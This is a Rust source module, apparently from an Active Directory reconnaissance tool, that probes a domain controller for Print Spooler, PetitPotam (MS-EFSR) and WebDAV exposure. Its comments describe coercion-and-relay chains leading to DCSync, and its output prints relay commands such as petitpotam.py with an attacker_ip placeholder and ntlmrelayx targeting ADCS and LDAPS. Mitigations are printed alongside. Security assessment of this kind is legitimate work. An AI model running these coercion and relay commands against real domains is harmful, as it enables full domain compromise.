use super::*;

/// Probe the DC Print Spooler RPC endpoint (MS-RPRN / \pipe\spoolss on port 445).
/// A running Spooler on a DC enables coercion attacks: SpoolSample/printerbug can
/// force DC authentication to any host - combine with unconstrained delegation for
/// full domain compromise, or with NTLM relay (Responder + ntlmrelayx).
pub(super) async fn check_print_spooler(dc: &str, out: &Output) -> bool {
    use std::time::Duration;
    use tokio::net::TcpStream;

    // Lightweight check: can we reach port 445?  Full RPC bind to \pipe\spoolss
    // would require MS-RPCE negotiation; a reachable 445 combined with lack of
    // SMB-signing enforcement is sufficient for SpoolSample to work.
    let addr = format!("{}:445", dc);
    let reachable = tokio::time::timeout(Duration::from_secs(3), TcpStream::connect(&addr))
        .await
        .map(|r| r.is_ok())
        .unwrap_or(false);

    if !reachable {
        out.info(&format!(
            "Print Spooler: SMB port 445 not reachable on {} - Spooler probe skipped",
            dc
        ));
        return false;
    }

    // Send SMB2 Negotiate + TreeConnect to IPC$ + Named pipe check for \spoolss
    // We use a minimal probe: connect to 445 and check if the negotiate succeeds.
    // A DC with Spooler disabled will still have 445 open but won't have \spoolss.
    // Without a full SMB session we can't distinguish - report as "potentially exposed"
    // and recommend SpoolSample / impacket-rpcdump to confirm.
    // 445 being open does NOT prove the Spooler service is running - that needs an
    // RPC bind to \pipe\spoolss, which we do not perform. Report reachability only
    // and tell the operator to verify the service.
    out.info(&format!(
        "Print Spooler (MS-RPRN): SMB/445 reachable on {} - Spooler service NOT verified (confirm: impacket-rpcdump {} | grep -i spoolss)",
        dc, dc
    ));
    out.info(
        "  If Spooler is confirmed running: SpoolSample/printerbug can coerce DC auth -> relay or TGT capture",
    );
    out.warn(
        "  Mitigate: Stop-Service Spooler + Set-Service Spooler -StartupType Disabled on all DCs",
    );
    true
}

/// PetitPotam (MS-EFSR) coercion detection.
///
/// EFS RPC (MS-EFSR) on Windows allows unauthenticated coercion of NTLM authentication
/// via EfsRpcOpenFileRaw and similar calls. When ADCS with ESC8 (HTTP enrollment) is
/// present, this creates a direct path: coerce DC -> relay NTLM to CA -> get DC certificate
/// -> authenticate as DC$ -> DCSync.
///
/// Detection: check if port 445 is reachable (prerequisite). Full EFS RPC bind would
/// require MS-RPCE; we report the coercion opportunity based on port reachability and
/// ADCS ESC8 combination.
pub(super) async fn check_efs_coercion(dc: &str, out: &Output) -> bool {
    use std::time::Duration;
    use tokio::net::TcpStream;

    let addr = format!("{}:445", dc);
    let reachable = tokio::time::timeout(Duration::from_secs(2), TcpStream::connect(&addr))
        .await
        .map(|r| r.is_ok())
        .unwrap_or(false);

    if !reachable {
        // EFS runs on 445; without it, coercion via MS-EFSR is not possible from outside
        return false;
    }

    // Reachability of 445 is not proof that MS-EFSR coercion works (it depends on
    // the patch level and EFS RPC availability, which we do not probe). Report it
    // as an unverified opportunity, not a confirmed one.
    out.info(&format!(
        "PetitPotam (MS-EFSR): SMB/445 reachable on {} - EFS coercion NOT verified (depends on patch level)",
        dc
    ));
    out.info(&format!(
        "  If unpatched, coerce DC auth: petitpotam.py <attacker_ip> {}",
        dc
    ));
    out.info("  Relay to ADCS: ntlmrelayx.py -t 'http://<CA>/certsrv/certfnsh.asp' -smb2support --adcs --template DomainController");
    out.info("  Mitigate: KB5005413 (Aug 2021 patch) - restricts unauthenticated EFS RPC calls");
    // Returns reachability of the prerequisite port, not a verified vulnerability.
    true
}

/// Detect hosts with the WebClient (WebDAV) service running on port 80.
/// WebClient enables NTLM relay over WebDAV - attacker can coerce auth via
/// UNC paths like \\attacker@80\share without needing Responder or SMB.
/// This is particularly useful for PetitPotam/PrinterBug relay when SMB signing
/// is enforced (port 445 blocked) but HTTP is not.
///
/// Detection: send HTTP OPTIONS to port 80 with a WebDAV-style request.
/// A WebDAV-enabled server responds with "DAV:" header; plain IIS/Apache won't.
pub(super) async fn check_webdav_hosts(dc: &str, out: &Output) -> Vec<String> {
    use std::time::Duration;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::TcpStream;

    let mut hosts_with_webdav = Vec::new();

    // Check the DC first - a DC with WebClient is a critical relay target
    let candidates = vec![dc.to_string()];

    for host in candidates {
        let addr = format!("{}:80", host);
        let stream = tokio::time::timeout(Duration::from_secs(3), TcpStream::connect(&addr)).await;
        let mut stream = match stream {
            Ok(Ok(s)) => s,
            _ => continue, // port 80 not open
        };

        // Send HTTP OPTIONS - WebDAV servers include a "DAV:" response header
        let request = format!(
            "OPTIONS / HTTP/1.1\r\nHost: {}\r\nUser-Agent: rift-recon/1.0\r\nConnection: close\r\n\r\n",
            host
        );
        if stream.write_all(request.as_bytes()).await.is_err() {
            continue;
        }
        let mut response = vec![0u8; 1024];
        let n = match tokio::time::timeout(Duration::from_secs(3), stream.read(&mut response)).await
        {
            Ok(Ok(n)) => n,
            _ => continue,
        };

        let resp_str = String::from_utf8_lossy(&response[..n]).to_ascii_lowercase();
        // WebDAV servers respond with "dav:" or include PROPFIND in Allow header
        if resp_str.contains("dav:") || resp_str.contains("propfind") {
            out.warn(&format!(
                "WebDAV (WebClient): {} has WebDAV service on port 80 - NTLM relay via webdav:// UNC possible",
                host
            ));
            out.warn(&format!(
                "  Relay: ntlmrelayx -t ldaps://{} -wh {} --delegate-access",
                host, host
            ));
            hosts_with_webdav.push(host);
        }
    }

    if hosts_with_webdav.is_empty() {
        out.info(&format!(
            "WebDAV: port 80 not open or no WebClient service detected on {}",
            dc
        ));
    }
    hosts_with_webdav
}
